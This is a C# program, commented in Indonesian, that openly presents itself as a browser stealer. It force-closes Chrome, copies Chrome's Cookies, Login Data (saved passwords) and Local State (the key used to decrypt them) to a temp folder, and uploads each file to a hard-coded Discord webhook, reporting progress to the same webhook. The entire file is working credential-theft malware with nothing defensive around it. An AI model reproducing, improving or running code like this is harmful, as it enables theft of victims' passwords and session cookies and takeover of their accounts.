using System;
using System.IO;
using System.Net;
using System.Text;
using System.Diagnostics;
using System.Collections.Generic;
using System.Security.Cryptography;
using Newtonsoft.Json.Linq;

class Program
{
    // --- GANTI URL WEBHOOK DISCORD LO DI SINI ---
    static string webhook = "https://discordapp.com/api/webhooks/1474416812723798108/GcGyT2YjAUS-pgY8ZAeyYBptD2rJZtdKPZKRQdDUvPSITNrO3LTmveDkGEIywqswxcDr";

    static void Main()
    {
        // Biar bisa kirim ke Discord (Wajib TLS 1.2)
        ServicePointManager.Expect100Continue = true;
        ServicePointManager.SecurityProtocol = (SecurityProtocolType)3072;

        try
        {
            SendMsg("🚀 **Stealer Started!** Sedang mencoba mengambil data...");

            // 1. Matikan Chrome (Biar database gak kelock)
            foreach (var proc in Process.GetProcessesByName("chrome"))
            {
                try { proc.Kill(); } catch { }
            }
            System.Threading.Thread.Sleep(2000); // Tunggu proses beneran mati

            string appData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

            // Path buat Cookies dan Login Data (Password)
            string[] paths = {
                appData + @"\Google\Chrome\User Data\Default\Network\Cookies",
                appData + @"\Google\Chrome\User Data\Default\Login Data",
                appData + @"\Google\Chrome\User Data\Local State"
            };

            using (WebClient client = new WebClient())
            {
                foreach (string path in paths)
                {
                    if (File.Exists(path))
                    {
                        string fileName = Path.GetFileName(path);
                        string tempPath = Path.Combine(Path.GetTempPath(), fileName + "_dump.db");

                        try
                        {
                            File.Copy(path, tempPath, true);
                            client.UploadFile(webhook, "POST", tempPath);
                            File.Delete(tempPath);
                            SendMsg("✅ Berhasil kirim: " + fileName);
                        }
                        catch (Exception e)
                        {
                            SendMsg("❌ Gagal copy/kirim " + fileName + ": " + e.Message);
                        }
                    }
                    else
                    {
                        SendMsg("⚠️ File tidak ditemukan: " + Path.GetFileName(path));
                    }
                }
            }
            SendMsg("🏁 **Selesai!** Cek file lampiran di atas.");
        }
        catch (Exception ex)
        {
            SendMsg("💀 **Fatal Error:** " + ex.Message);
        }
    }

    static void SendMsg(string text)
    {
        try
        {
            using (WebClient client = new WebClient())
            {
                client.Headers[HttpRequestHeader.ContentType] = "application/json";
                string payload = "{\"content\":\"" + text + "\"}";
                client.UploadString(webhook, payload);
            }
        }
        catch { }
    }
}